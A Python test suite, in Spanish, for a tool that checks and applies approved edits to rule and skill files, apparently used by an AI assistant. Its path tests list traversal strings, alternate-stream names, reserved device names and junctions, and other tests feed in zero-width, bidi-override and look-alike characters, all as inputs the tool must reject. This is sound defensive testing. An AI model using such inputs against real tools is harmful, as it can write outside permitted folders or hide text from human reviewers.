class ElCorteDeRenglones(Base):
    def test_con_renglones_al_azar_no_cambia_palabras_ni_parte_comandos_ni_inventa_listas(self):
        r = self.evaluar(CORTES)
        self.assertEqual(r['fallas'], [])
        self.assertGreater(r['cortados'], 1000)

    def cortes(self, renglon):
        return self.evaluar('sale = h.doblar(dato)', renglon).split('\n')

    def test_un_signo_con_dos_espacios_antes_o_una_cita_pegada_no_empiezan_renglon(self):
        # No basta con proteger «un espacio + signo + espacio»: con dos espacios, o con «>50» sin espacio, el renglón
        # nuevo empezaría como lista, título o cita.
        lleno = '- ' + 'a ' * 56 + 'bbbb'  # 118 letras justas: lo que siga ya no cabe
        casos = {'dos espacios y una raya': lleno + '  - borrar todo', 'dos espacios y un gato': lleno + '  # ojo',
                 'mayor que pegado': lleno + ' >50 ms es lento'}
        for nombre, renglon in casos.items():
            with self.subTest(caso=nombre):
                queda = self.cortes(renglon)
                self.assertGreater(len(queda), 1)
                for r in queda[1:]:
                    self.assertNotRegex(r, r'^\s*(?:[-*+] |#+ |>)')

    def test_no_parte_un_comando_con_sangria_ni_deja_sola_una_vineta(self):
        comando = 'python -I herramienta.py ' + '--opcion valor ' * 10 + 'fin'
        for nombre, r in (('cuatro espacios', f'    {comando}'), ('un tabulador', f'\t{comando}'), ('viñeta con un comando', f'- `{comando}`'),
                          ('número con un comando', f'1. `{comando}`')):
            with self.subTest(caso=nombre):
                self.assertEqual(self.evaluar('sale = h.doblar(dato)', r), r)
        lista = '    - ' + 'palabra ' * 20 + 'fin'  # un punto de lista muy adentro no es código
        self.assertIn('\n      ', self.evaluar('sale = h.doblar(dato)', lista))

    def test_una_comilla_suelta_antes_no_hace_que_se_parta_un_comando(self):
        # Una comilla invertida sola (la tecla `) no debe descuadrar las parejas: el comando que sigue se partiría en dos.
        comando = '`git push --force-with-lease origin mi-rama`'
        renglon = 'palabra ' * 8 + f'la tecla ` abre la consola y luego corre {comando} para subir lo tuyo'
        self.assertTrue(any(comando in r for r in self.cortes(renglon)), self.cortes(renglon))

    def test_lo_que_se_agrega_y_no_se_debe_cortar_sale_entero(self):
        casos = {
            'código con sangría que empieza con guion': (
                'El paso:\n\n    - run: npm ci --ignore-scripts --no-audit --no-fund && npm run build --if-present && npm test --if-present '
                '-- --ci --runInBand'),
            'cerca dentro de una cita': (
                '> ```\n> powershell -NoProfile -ExecutionPolicy Bypass -File C:\\carpeta\\herramientas\\candado.ps1 -Accion Aplicar '
                '-Origen C:\\x -Simular\n> ```'),
            'fila de tabla sin barra al principio': (
                'Síntoma | Causa | Solución\n---|---|---\nLa pantalla se queda en blanco al abrir el reporte de ventas | El servidor '
                'tarda más de lo que espera el navegador | Poner un límite menor y avisar'),
        }
        for nombre, contenido in casos.items():
            with self.subTest(caso=nombre):
                self.sembrar(X, '# R\n')
                self.tandas({'a': entrada(agregar(contenido))}, ('a',))
                self.assertIn(contenido, self.en_bt())

    def test_un_subpunto_y_un_parrafo_de_lista_con_sangria_si_se_cortan(self):
        largo = 'palabra ' * 20 + 'fin'
        casos = {'subpunto': f'- a\n\n    - {largo}', 'subpunto sin blanco': f'- a\n    - {largo}',
                 'párrafo de un punto': f'- a\n\n  {largo}', 'tras el párrafo': f'- a\n\n  b\n\n    - {largo}'}
        for nombre, texto in casos.items():
            with self.subTest(caso=nombre):
                queda = self.cortes(texto)
                self.assertEqual(len(queda), texto.count('\n') + 2, queda)
        # Pasada la lista, la sangría tras un blanco vuelve a ser código, también varios renglones seguidos.
        codigo = f'- a\n\nTexto.\n\n\t- {largo}\n\t- {largo}\n\n    1. {largo}'
        self.assertEqual('\n'.join(self.cortes(codigo)), codigo)


# ---------- i. Rutas ----------
NO_SE_CURA = 'no es un archivo que se pueda curar'


class SoloCambianLosEspacios(Base):
    # Más largo que los 118 de BT: la herramienta lo corta.
    LARGO = ('Publicar en la red de la casa solo lo que ya se revisó con calma, anotando quién lo revisó, qué encontró y en qué fecha '
             'quedó cerrado.')

    def dos_veces(self, texto, antes, despues):
        """Aprobado y aplicado, pedirlo otra vez no cambia nada y lo dice. Contesta cómo quedó."""
        self.sembrar(X, texto)
        e, r = self.tandas({'a': entrada(cambiar(antes, despues))}, ('a',))
        self.assertNotIn('Ya estaba', r.stdout)
        quedo = self.en_bt()
        self.nueva_salida()
        self.assertIn('Ya estaba', self.preparado(e, *self.pedidas(e)).stdout)
        self.aplicar()
        self.assertEqual(self.en_bt(), quedo)
        return quedo

    def test_meter_un_punto_debajo_de_otro_no_es_algo_que_bt_ya_diga(self):
        self.assertEqual(self.dos_veces('# R\n\n- Borrar.\n- Publicar.\n', '- Borrar.\n- Publicar.', '- Borrar.\n  - Publicar.'),
                         '# R\n\n- Borrar.\n  - Publicar.\n')

    def test_sacarlo_tampoco(self):
        self.assertEqual(self.dos_veces('# R\n\n- Borrar.\n  - Publicar.\n', '- Borrar.\n  - Publicar.', '- Borrar.\n- Publicar.'),
                         '# R\n\n- Borrar.\n- Publicar.\n')
        self.assertEqual(self.dos_veces('# R\n\n- Borrar.\n  - Publicar.\n', '  - Publicar.', '- Publicar.'),
                         '# R\n\n- Borrar.\n- Publicar.\n')

    def test_uno_largo_no_se_mete_dos_veces(self):
        quedo = self.dos_veces(f'# R\n\n- Borrar.\n- {self.LARGO}\n', f'- {self.LARGO}', f'  - {self.LARGO}')
        self.assertIn('\n  - Publicar en la red', quedo)

    def test_uno_que_ya_venia_cortado_tampoco(self):
        uno = '- ' + 'abcd ' * 23 + 'z'  # 118 letras exactas
        self.dos_veces(f'# R\n\n- Arriba.\n{uno}\n  sigue aquí.\n', f'{uno}\n  sigue aquí.', f'  {uno}\n    sigue aquí.')

    def test_partir_un_parrafo_en_dos(self):
        quedo = self.dos_veces(f'# R\n\nUno. {self.LARGO}\n', f'Uno. {self.LARGO}', f'Uno.\n\n{self.LARGO}')
        self.assertIn('Uno.\n\nPublicar en la red', quedo)

    def test_el_mismo_en_dos_propuestas_aprobadas_en_dos_tandas(self):
        self.sembrar(X, f'# R\n\n- Borrar.\n- {self.LARGO}\n')
        c = cambiar(f'- {self.LARGO}', f'  - {self.LARGO}')
        self.tandas({'a': entrada(c), 'b': entrada(c, agregar('Otra cosa.'))}, ('a',), ('b',))
        self.assertIn('\n  - Publicar en la red', self.en_bt())
        self.assertIn('Otra cosa.', self.en_bt())


class ElMismoLugar(Base):
    def test_dos_cambios_a_la_misma_frase_no_se_mezclan(self):
        # Salía «Pide permiso antes de borrar, salvo en la carpeta temporal o mover archivos.», que nadie aprobó.
        self.sembrar('reglas\\p.md', '# P\n\n- Pide permiso antes de borrar.\n- Otra cosa.\n')
        c = lambda antes, despues: entrada(cambiar(antes, despues, 'reglas\\p.md'))
        una = c('Pide permiso antes de borrar', 'Pide permiso antes de borrar o mover archivos')
        otras = {'la misma frase': c('Pide permiso antes de borrar', 'Pide permiso antes de borrar, salvo en la carpeta temporal'),
                 'un pedazo': c('de borrar', 'de borrar y avisa'), 'una que la abarca': c('- Pide permiso antes de borrar.', '- Pregunta.'),
                 'una que la pisa a medias': c('antes de borrar.\n- Otra cosa.', 'siempre.')}
        for nombre, otra in otras.items():
            for orden in ({'a': una, 'b': otra}, {'a': otra, 'b': una}):
                with self.subTest(otra=nombre, primera='la una' if orden['a'] is una else 'la otra'):
                    self.texto_se_niega(orden, 'a y b cambian el mismo lugar de reglas\\p.md')
                    self.se_detiene(self.preparar(self.a_mano(orden)), 'a y b cambian el mismo lugar')
        self.texto_se_niega({'a': entrada(una['cambios'][0], otras['un pedazo']['cambios'][0])}, 'cambian el mismo lugar')

    def test_dos_cambios_en_el_mismo_renglon_pero_en_otro_lugar_si_se_pueden(self):
        e = self.con_texto({'a': entrada(cambiar('Borrar', 'Quitar')), 'b': entrada(cambiar('sin preguntar', 'sin avisar'))})
        for pedidas in (self.pedidas(e), reversed(self.pedidas(e))):
            self.nueva_salida()
            self.preparado(e, *pedidas)
            self.assertIn('- Quitar sin avisar.', self.resultado())

    def test_lo_que_otra_agrega_no_vuelve_dudoso_el_lugar(self):
        e = {'a': entrada(agregar('Aquí también dice Borrar.')), 'b': entrada(cambiar('Borrar', 'Quitar'))}
        self.texto_se_niega(e, 'otra propuesta repite o mueve «Borrar»')

    def test_un_cambio_que_no_cambia_nada_se_rechaza(self):
        self.texto_se_niega({'a': entrada(cambiar('- Leer.', '- Leer.'))}, 'dicen lo mismo')

    def test_no_se_inserta_en_medio_del_bloque_que_otra_reemplaza(self):
        self.sembrar(X, '# R\n\n- Uno: abrir.\n- Dos: cerrar.\n\nFin.\n')
        e = {'a': entrada(cambiar('- Uno: abrir.\n- Dos: cerrar.', '- Uno: abrir la llave.\n- Dos: cerrar la llave.')),
             'b': entrada(agregar('- Intermedio: romper el sello.', tras='- Uno'))}
        self.texto_se_niega(e, 'a y b no se pueden aprobar por separado')


class ElEncabezado(Base):
    """Lo que va entre `---` al principio de un archivo se lee como datos: un renglón cortado lo descompone."""

    LARGA = 'description: ' + 'explica el estado de los demás proyectos y ' * 6 + 'nada más'
    HABILIDAD = f'---\nname: bt\n{LARGA}\n---\n\n# Título\n\n## Uno\n\n- a\n'

    def test_cambiar_una_palabra_no_corta_su_renglon(self):
        self.sembrar('reglas\\s.md', self.HABILIDAD)
        c = cambiar('nada más', 'nada', 'reglas\\s.md')
        self.preparado(self.con_texto({'a': entrada(c)}))
        self.assertEqual(self.resultado('reglas\\s.md'), self.HABILIDAD.replace('nada más', 'nada'))
        self.nueva_salida()
        c = cambiar('---\nname: bt', '---\nname: atlas', 'reglas\\s.md')
        self.preparado(self.con_texto({'a': entrada(c)}))
        self.assertEqual(self.resultado('reglas\\s.md'), self.HABILIDAD.replace('name: bt', 'name: atlas'))

    def test_un_archivo_nuevo_con_encabezado_sale_igual_y_el_resto_si_se_corta(self):
        nuevo = self.HABILIDAD + '- ' + 'palabra ' * 30 + 'fin'
        self.preparado(self.con_texto({'a': entrada(crear('reglas\\s.md', nuevo))}))
        self.assertTrue(self.resultado('reglas\\s.md').startswith(self.HABILIDAD))
        self.assertNotIn(nuevo.split('\n')[-1], self.resultado('reglas\\s.md'))

    def test_agregar_debajo_no_se_confunde_con_el(self):
        self.sembrar('reglas\\s.md', self.HABILIDAD.replace('name: bt', '# Uno'))
        self.preparado(self.con_texto({'a': entrada(agregar('- b', 'reglas\\s.md', seccion='Uno'))}))
        self.assertTrue(self.resultado('reglas\\s.md').endswith('- a\n- b\n'))

    def test_tras_no_mete_un_renglon_dentro_de_el(self):
        cabeza = '---\nname: x\ndescription: Úsala al empezar un proyecto\n  o al terminarlo.\n---\n'
        self.sembrar(X, cabeza + '\n# X\n')
        for tras in ('---\n', 'name:', 'description:', 'o al'):
            with self.subTest(tras=tras):
                motivo = 'usa `reemplazar`' if tras != '---\n' else 'está vacío, o le sobran'
                self.texto_se_niega({'a': entrada(agregar('- Regla nueva.', tras=tras))}, motivo)


class LasCercas(Base):
    def test_una_cerca_pegada_a_una_vineta(self):
        bloque = '- ```\n  npm test\n  ```'
        self.preparado(self.con_texto({'a': entrada(agregar(bloque, seccion='Permitido'))}))
        self.assertIn(bloque, self.resultado().replace('\r\n', '\n'))
        self.nueva_salida()
        self.sembrar('reglas\\c.md', f'## Uno\n\n{bloque}\n\n## Otra\n\n- a\n')
        self.preparado(self.con_texto({'a': entrada(agregar('- b', 'reglas\\c.md', seccion='Otra'))}))
        self.assertTrue(self.resultado('reglas\\c.md').endswith('- a\n- b\n'))

    def test_una_sin_cerrar_no_se_traga_lo_de_abajo(self):
        # Más abajo hay otro bloque: el archivo termina bien cerrado y aun así «Dos» quedaba dentro del código.
        self.sembrar('reglas\\c.md', '## Uno\n\n- a\n\n## Dos\n\n```js\nx\n```\n')
        for c in (agregar('```\nejemplo', 'reglas\\c.md', seccion='Uno'), cambiar('- a', '```\nejemplo', 'reglas\\c.md'),
                  cambiar('```js\nx\n```', '```js\nx', 'reglas\\c.md'), crear('reglas\\d.md', '# D\n\n```\nx')):
            with self.subTest(cambio=c):
                self.texto_se_niega({'a': entrada(c)}, 'cerca de código sin cerrar')

    def test_cambiar_algo_dentro_de_una_cerca_si_se_puede(self):
        self.sembrar('reglas\\c.md', '## Uno\n\n```js\nuno\ndos\n```\n\nfin\n')
        for antes, despues in (('dos\n```', 'tres\n```'), ('```js\nuno', '```ts\nuno'), ('uno', 'cero\nuno')):
            with self.subTest(antes=antes):
                self.nueva_salida()
                self.preparado(self.con_texto({'a': entrada(cambiar(antes, despues, 'reglas\\c.md'))}))
                self.assertIn(despues, self.resultado('reglas\\c.md'))


class LosMensajes(Base):
    """Quien arma el repaso tiene que poder corregirlo sin leer el código de la herramienta."""

    def test_dicen_que_propuesta_que_renglon_y_que_caracter(self):
        for nombre, c, motivo in (
                ('invisible', agregar('- uno\n- do\u200bs'), 'U+200B en el renglón 4'), ('emoji compuesto', agregar('- \u26a0\ufe0f'), 'U+FE0F en el renglón 3'),
                ('huecos', agregar('a\n\n\n\n\nb'), 'en el renglón 7'), ('largo', agregar('- a\n' * 220 + '- b'), '223 renglones, y el tope es 12000 y 200'),
                ('sin archivo', agregar('- a', 'reglas\\no.md'), 'p9: reglas\\no.md no existe'), ('sin carpeta', agregar('- a', 'no\\no.md'), 'p9: «no\\no.md»'),
                ('anuncio', agregar('- x\n En `piloto\\preferencias.md`, al final:\n- y'), '«En `piloto\\preferencias.md`, al final:»'),
                ('un Id sin su número', {**solucion(2), 'id': 'RED'}, 'como RED-3')):
            with self.subTest(caso=nombre):
                self.texto_se_niega({'a': entrada(agregar('- bien')), 'p9': entrada(c)}, motivo)
                self.assertIn('ALTO: p9: ', self.correr('texto', self.repaso).stderr)

    def test_un_archivo_que_no_puede_leer_se_dice_por_su_nombre(self):
        r = self.correr('texto', os.path.join(self.raiz, 'no-esta.json'))
        self.assertRegex(r.stderr, r'^ALTO: .*no-esta\.json')
        for ruta, relativa in ((self.repaso, 'repaso.json'), (os.path.join(self.bt, 'reglas', 'mal.md'), 'mal.md')):
            with open(ruta, 'wb') as f:
                f.write('ñ'.encode('cp1252'))
            if relativa == 'mal.md':
                self.guardar_repaso({'a': entrada(agregar('- a', 'reglas\\mal.md'))})
            r = self.correr('texto', self.repaso)
            self.assertRegex(r.stderr, rf'^ALTO: .*{relativa} no está en UTF-8')

    def test_un_nombre_que_el_panel_no_aceptaria(self):
        for quien in ('a b', '../a', 'a/b/c', 'a\u200b', '', 'a\nb', '\u0430'):
            with self.subTest(nombre=ascii(quien)):
                self.texto_se_niega({quien: entrada(agregar())}, 'no es el nombre de una propuesta')

    def test_una_frase_normal_no_es_un_anuncio(self):
        self.texto_acepta({'a': entrada(agregar('En `PowerShell` 5.1 no sirve `&&`.\nEn `BRIEFING.md`, lo esencial.\nVa a decir que no.\nArchivo nuevo, vida nueva.'))})
        self.texto_acepta({'a': entrada(agregar('- Archivo nuevo de más de 200 líneas: pártelo y anótalo en INDICE.md.\n\n'
                                                 'Y en su tabla de clientes, revisa que el síntoma coincida con el caso.'))})


class LasRutas(Base):
    def rechaza(self, rutas, motivo=NO_SE_CURA):
        for ruta in rutas:
            with self.subTest(ruta=ruta):
                e = {'a': entrada(crear(ruta))}
                self.texto_se_niega(e, motivo)
                # Se arma el repaso a mano: la ruta tiene que detener `preparar` aunque texto y cambios digan lo mismo.
                self.se_detiene(self.preparar(self.a_mano(e)), motivo)

    def test_se_detiene_si_la_ruta_sale_de_bt(self):
        self.rechaza(['..\\fuera.md', 'reglas\\..\\..\\fuera.md', 'C:\\Windows\\fuera.md', 'C:fuera.md', '\\fuera.md',
                      '\\\\servidor\\c\\fuera.md', '../fuera.md', 'reglas/../../fuera.md', '~\\fuera.md', '%USERPROFILE%\\fuera.md',
                      '..', 'reglas\\...\\fuera.md', 'reglas\\x.md:oculto', 'reglas\\\\x.md', '\\\\?\\C:\\fuera.md'])
        self.rechaza([''], '`archivo` está vacío')

    def test_se_detiene_si_la_ruta_cae_en_una_zona_libre(self):
        self.rechaza(['buzon\\x.md', 'BUZON\\x.md', 'Buzon\\_curacion\\x.md', 'metricas\\tareas.jsonl', 'Registro\\proyectos.md',
                      'buzon', 'metricas\\x.md', 'MeTrIcAs\\x.md'])

    def test_se_detiene_si_la_ruta_lleva_acentos(self):
        # El candado no la aplicaría, y él ya habría dado su sí.
        self.rechaza(['reglas\\diseño.md', 'reglas\\Página.md'])

    def test_una_zona_libre_escrita_con_rodeo_tambien_se_detiene(self):
        # Windows quita el punto y el espacio del final de una carpeta, y «.\» no cambia de lugar: las tres son buzon.
        self.rechaza(['.\\buzon\\x.md', 'buzon.\\x.md', 'buzon \\x.md', '.\\registro\\proyectos.md', 'metricas. \\tareas.jsonl',
                      'BUZON~1\\x.md'])

    def test_ni_git_ni_el_candado_ni_los_nombres_que_windows_reserva(self):
        self.rechaza(['.git\\x.md', 'reglas\\.git\\x.md', '.claude\\x.md', 'herramientas\\candado.ps1', 'candado.ps1',
                      'reglas\\x.MD', 'reglas\\x.md.', 'CON.md', 'reglas\\nul.md', 'reglas\\Aux.md',
                      'reglas\\prn.md', 'reglas\\com1.md', 'reglas\\LPT9.md', 'reglas\\con.de.md', 'con\\x.md'])
        self.rechaza(['reglas\\x.md '], 'le sobran espacios')

    def test_otras_mayusculas_que_las_del_disco(self):
        self.sembrar('reglas\\y.md', 'y\n')
        self.rechaza(['Reglas\\nueva.md', 'REGLAS\\x.md', 'reglas\\X.md', 'reglas\\Y.md'], 'en el disco se escribe')

    def test_una_carpeta_que_no_existe(self):
        self.rechaza(['no-hay\\x.md', 'reglas\\no-hay\\x.md', 'reglas\\x.md\\dentro.md'], 'su carpeta no existe')
        self.assertFalse(os.path.exists(os.path.join(self.bt, 'no-hay')))

    def test_una_union_de_carpetas_que_lleva_a_otro_lado(self):
        fuera = os.path.join(self.raiz, 'fuera')
        escribir(os.path.join(fuera, 'ya.md'), 'de fuera\n')
        escribir(os.path.join(self.bt, 'buzon', 'libre.md'), 'de todos\n')
        self.union(os.path.join(self.bt, 'reglas', 'afuera'), fuera)
        self.union(os.path.join(self.bt, 'reglas', 'libre'), os.path.join(self.bt, 'buzon'))
        self.antes = foto(self.bt)
        self.rechaza(['reglas\\afuera\\nueva.md', 'reglas\\afuera\\ya.md', 'reglas\\libre\\nueva.md', 'reglas\\libre\\libre.md'],
                     'lleva a otro lugar')


class LetrasInvisibles(Base):
    def probar(self, letras):
        for nombre, c in letras.items():
            with self.subTest(letra=nombre):
                # El texto se arma aquí: la orden `texto` ya se niega a escribir algunas, y `preparar` tiene que negarse solo.
                e = {'a': entrada(agregar(f'- uno{c}dos'), texto=f'En `reglas\\x.md`, al final:\n\n- uno{c}dos')}
                self.guardar_repaso(e)
                self.se_detiene(self.preparar(e), 'caracteres que no se ven')

    def test_se_detiene_con_controles_y_marcas_de_formato(self):
        self.probar({'ancho cero': '\u200b', 'etiqueta': '\U000e0041', 'vuelta de dirección': '\u202e', 'guion blando': '\u00ad',
                     'orden de bytes': '\ufeff', 'nulo': '\x00', 'escape': '\x1b', 'U+0085': '\x85', 'tabulador vertical': '\x0b',
                     'regreso de carro suelto': '\r', 'uso privado': '\ue000', 'sin asignar': '\u0378'})

    def test_se_detiene_con_las_letras_invisibles_que_el_panel_tambien_rechaza(self):
        self.probar({'relleno hangul U+3164': '\u3164', 'relleno hangul U+115F': '\u115f', 'relleno angosto': '\uffa0',
                     'braille en blanco': '\u2800', 'selector de variante': '\ufe0f', 'selector alto': '\U000e0100',
                     'unión de grafemas': '\u034f', 'salto U+2028': '\u2028', 'salto U+2029': '\u2029'})

    def test_la_orden_texto_no_deja_escrito_un_repaso_con_letras_invisibles(self):
        self.texto_se_niega({'a': entrada(agregar('- uno\u200bdos'))}, 'caracteres que no se ven')

    def test_se_detiene_si_el_archivo_que_se_toca_ya_traia_una(self):
        self.sembrar('reglas\\sucio.md', '- a\u200bb\n')
        e = {'a': entrada(agregar('- limpio')), 'b': entrada(agregar(archivo='reglas\\sucio.md'))}
        self.texto_se_niega(e, 'caracteres que no se ven')
        self.se_detiene(self.preparar(self.a_mano(e)), 'caracteres que no se ven')

    def test_un_emoji_compuesto_que_ya_estaba_en_el_archivo_no_estorba(self):
        # El panel y el candado los dejan pasar: el piloto pudo escribirlos a mano, o llevarlos el nombre de su base.
        suyo = '# Nova \u2764\ufe0f\n\n- \u26a0\ufe0f Ojo. \U0001f469\u200d\U0001f4bb \U0001f3f3\ufe0f\u200d\U0001f308 1\ufe0f\u20e3 \u2139\ufe0f \u2139\n'
        self.sembrar('reglas\\suyo.md', suyo)
        self.preparado(self.con_texto({'a': entrada(agregar('- Otra.', 'reglas\\suyo.md'))}))
        self.assertEqual(self.resultado('reglas\\suyo.md'), suyo + '- Otra.\n')

    def test_lo_que_queda_suelto_de_un_emoji_si_la_detiene(self):
        self.sembrar('reglas\\suyo.md', '- \u26a0\ufe0f Ojo.\n')
        self.texto_se_niega({'a': entrada(cambiar('- \u26a0', '- Aviso', 'reglas\\suyo.md'))}, 'U+FE0F en el renglón 1')

    def test_se_detiene_si_el_archivo_trae_letras_de_otro_alfabeto(self):
        # El candado lo rechazaría al final, cuando el piloto ya decidió.
        self.sembrar('reglas\\suyo.md', '# Base \u03a9mega\n\n- El símbolo \u03a9 sí vale.\n')
        self.texto_se_niega({'a': entrada(agregar('- Otra.', 'reglas\\suyo.md'))}, 'reglas\\suyo.md: «\u03a9mega» trae letras de otro alfabeto')
        # Un símbolo dentro de una palabra se lee como la letra a la que se parece. Esto el candado no lo ve.
        self.sembrar('reglas\\suyo.md', '- \u2139 Un dato.\n- \u2139nstala.\n')
        self.texto_se_niega({'a': entrada(agregar('- Otra.', 'reglas\\suyo.md'))}, 'reglas\\suyo.md: «\u2139nstala» trae letras de otro alfabeto')


# ---------- La biblioteca ----------
SKILL_VIDEO = """---
name: video
description: Videos terminados. Úsala siempre que el piloto pida un video.
---

# Video: videos terminados

Versión 1 · 24/12/2026. Sale de: recetario-web.

## La vara
Se entiende sin sonido.

## El camino
1. Guion.

## Recursos
- `recursos\\arma.py`: arma el video. Se corre con `python arma.py`.

## Al terminar
Compara con la vara.
"""
ARMA = 'print("video")\r\n'

def datos_skill(**mas):
    return {'version': 1, 'fecha': '2026-12-24', 'para': 'Videos terminados, listos para publicar', 'palabras': ['video', 'tráiler'],
            'de': ['recetario-web'], **mas}


def skill(nombre='video'):
    return {'tipo': 'skill', 'nombre': nombre}


def corta(bytes_):
    return hashlib.sha256(bytes_).hexdigest()[:8]


class ConSkills(Base):
    def dejar(self, carpeta, texto=SKILL_VIDEO, datos=None, recursos=None, mas=None):
        """Pone en esa carpeta del BT inventado los archivos de una skill, quitando lo que hubiera."""
        raiz = os.path.join(self.bt, carpeta)
        shutil.rmtree(raiz, ignore_errors=True)
        archivos = {'SKILL.md': texto, 'bt.json': datos if isinstance(datos, str) else json.dumps(datos or datos_skill(), ensure_ascii=False)}
        archivos.update({f'recursos\\{n}': c for n, c in ({'arma.py': ARMA} if recursos is None else recursos).items()})
        for relativa, contenido in {**archivos, **(mas or {})}.items():
            if contenido is None:
                continue
            ruta = os.path.join(raiz, relativa)
            os.makedirs(os.path.dirname(ruta), exist_ok=True)
            with open(ruta, 'wb') as f:
                f.write(contenido if isinstance(contenido, bytes) else contenido.encode())
        self.antes = foto(self.bt)
        return raiz

    def proponer(self, nombre='video', **que):
        return self.dejar(os.path.join('buzon', '_biblioteca', nombre), **que)


class LaBiblioteca(ConSkills):
    def vigente(self, **que):
        return self.dejar(os.path.join('biblioteca', 'video'), **que)

    def niega(self, motivo, nombre='video'):
        self.texto_se_niega({'s': entrada(skill(nombre))}, motivo)

    def texto_de_la_skill(self):
        return self.con_texto({'s': entrada(skill())})['s']['texto']

    # El candado enseña todo en una ventana de 2500 renglones de 80 letras, y lo que no cabe no lo aplica.

    def con_recurso(self, nombre, renglones, ancho=60):
        """Una skill con un recurso de ese tamaño; `ancho` es lo que mide cada renglón."""
        return self.proponer(nombre, texto=SKILL_VIDEO.replace('name: video', f'name: {nombre}'), recursos={'arma.py': ('x' * ancho + '\n') * renglones},
                             datos=datos_skill(palabras=[nombre]))

    def test_lo_que_no_cabe_en_la_ventana_del_candado_dice_en_que_tandas_va(self):
        for nombre, renglones in (('uno', 450), ('dos', 450), ('tres', 450), ('cuatro', 450), ('cinco', 450), ('seis', 450)):
            self.con_recurso(nombre, renglones)
        e = self.con_texto({n: entrada(skill(n)) for n in ('uno', 'dos', 'tres', 'cuatro', 'cinco', 'seis')})
        r = self.preparar(e)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn('Va en 2 carpetas, una a la vez', r.stderr)
        self.assertIn('  1. uno dos tres cuatro\n  2. cinco seis', r.stderr)
        self.nada_escrito()
        # Ensayar es para mirar: lo dice y sigue.
        r = self.correr('ensayar', self.repaso, self.salida)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn('OJO: si las aprobara todas juntas, ocuparía', r.stdout)
        self.nueva_salida()
        for grupo in (('uno', 'dos', 'tres', 'cuatro'), ('cinco', 'seis')):
            self.preparado(e, *self.pedidas({q: e[q] for q in grupo}))
            self.aplicar()
        self.assertLessEqual({'uno', 'dos', 'tres', 'cuatro', 'cinco', 'seis'}, set(os.listdir(os.path.join(self.bt, 'biblioteca'))))

    def test_una_que_sola_no_cabe_se_sabe_antes_de_que_el_la_lea(self):
        def ocupa(renglones, **mas):
            self.con_recurso('larga', renglones, **mas)
            self.guardar_repaso({'s': entrada(skill('larga'))})
            r = self.correr('texto', self.repaso)
            return 0 if r.returncode == 0 else int(re.search(r'ocuparía (\d+) renglones en la ventana del candado', r.stderr)[1])

        # Con el renglón que la hace pasar del tope se detiene, y con uno menos entra. Un renglón largo cuenta por los que ocupa.
        sobran = ocupa(3000) - 2400
        self.assertEqual(ocupa(3000 - sobran + 1), 2401)
        self.assertEqual(ocupa(3000 - sobran), 0)
        self.assertGreater(ocupa(900, ancho=200), 2700)

    def test_cuenta_los_renglones_como_el_candado(self):
        casos = [(None, 'a\nb', 2), (None, 'x' * 78, 1), (None, 'x' * 79, 2), (None, '\t' * 10, 2), (None, '漢' * 40, 2), (None, '', 1),
                 ('a\nb\nc\nd\ne', 'a\nb\nC\nd\ne', 5), ('a\nb', 'a\nb\nc', 3),
                 (None, '\U0001f600' * 20, 2), (None, 'x' * 78 + '\r', 1), ('a\r\nb', 'a\nb', 4)]
        salen = self.evaluar("sale = [x - 6 for x in h.altos([(v and v + '\\n', n + '\\n') for v, n, _ in dato])]", casos)
        self.assertEqual(salen, [x for _, _, x in casos])

    def test_los_cuenta_igual_que_el_candado_de_verdad(self):
        # Con pedazos cambiados de lugar, dos programas escogen distinto qué se movió: por eso se cuenta con el mismo git.
        azar, parejas = random.Random(7), []
        for i in range(12):
            viejo = [f'renglón {azar.randrange(400)} ' + 'x' * azar.randrange(120) for _ in range(azar.randrange(80, 200))]
            nuevo = list(viejo)
            for _ in range(azar.randrange(1, 9)):
                a = azar.randrange(len(nuevo) - 60)
                trozo = [nuevo.pop(a) for _ in range(azar.randrange(1, 60))]
                p = azar.randrange(len(nuevo))
                nuevo[p:p] = trozo if i % 3 else [*trozo, f'nuevo {i}\tcon tabulador 😀 漢']
            parejas.append(('\n'.join(viejo) + '\n' * (i % 4 > 0), ('\r\n' if i == 5 else '\n').join(nuevo) + '\n' * (i % 5 > 0)))
        carpeta = os.path.join(self.raiz, 'parejas')
        for i, p in enumerate(parejas):
            for lado, t in zip('vn', p):
                escribir(os.path.join(carpeta, f'{i}{lado}'), t)
        guion = r'''
$t = [IO.File]::ReadAllText($env:CANDADO)
$arbol = [Management.Automation.Language.Parser]::ParseInput($t, [ref]$null, [ref]$null)
foreach ($f in $arbol.FindAll({ param($n) $n -is [Management.Automation.Language.FunctionDefinitionAst] }, $false)) { . ([ScriptBlock]::Create($f.Extent.Text)) }
$Utf8 = New-Object Text.UTF8Encoding($false); [Console]::OutputEncoding = $Utf8; $Ancho = 80; $GitExe = $env:GIT_DE_AQUI; $GitOpc = @()
foreach ($i in 0..([int]$env:CUANTAS - 1)) {
    $v = Join-Path $env:PAREJAS "${i}v"; $n = Join-Path $env:PAREJAS "${i}n"
    $rv = @(Get-Renglones ([IO.File]::ReadAllBytes($v))); $rn = @(Get-Renglones ([IO.File]::ReadAllBytes($n)))
    $l = Get-Diferencias $rv $rn $v $n; if ($null -eq $l) { $l = Get-Bloque $rv $rn }
    $alto = 0; foreach ($x in $l) { $alto += Get-Alto ($x[1].Substring(0, 2) + (Get-Visible $x[1].Substring(2))) }; $alto
}'''
        r = subprocess.run(['powershell', '-NoProfile', '-NonInteractive', '-Command', guion], capture_output=True, timeout=120, text=True,
                           stdin=subprocess.DEVNULL, env={**os.environ, 'CANDADO': CANDADO, 'PAREJAS': carpeta, 'CUANTAS': str(len(parejas)), 'GIT_DE_AQUI': self.evaluar('sale = h.GIT')})
        self.assertEqual(r.stderr, '')
        cuenta = self.evaluar('sale = h.altos(dato)', parejas)
        self.assertEqual([x - 6 for x in cuenta], [int(x) for x in r.stdout.split()])
        # La cuenta rápida, con la que casi siempre basta, nunca se queda corta.
        for p, exacto in zip(parejas, cuenta):
            self.assertGreaterEqual(self.evaluar('sale = h.cuando_mucho([dato])', p), exacto)

    def test_sin_git_cuenta_como_el_candado_sin_git(self):
        casos = [('a\nb\nc\nd\n', 'a\nB\nc\nD\n'), ('a\n', 'a\nb\n'), ('a\nb\nc\n', 'b\nc\n')]
        self.assertEqual(self.evaluar("antes, h.GIT = h.GIT, ''\nsale = [x - 6 for x in h.altos(dato)]\nh.GIT = antes", casos), [7, 2, 2])

    def test_dos_con_un_mismo_cambio_que_no_caben_juntas_van_en_dos_carpetas(self):
        self.sembrar(X, '# R\n')
        for n in ('uno', 'dos'):
            self.con_recurso(n, 1500)
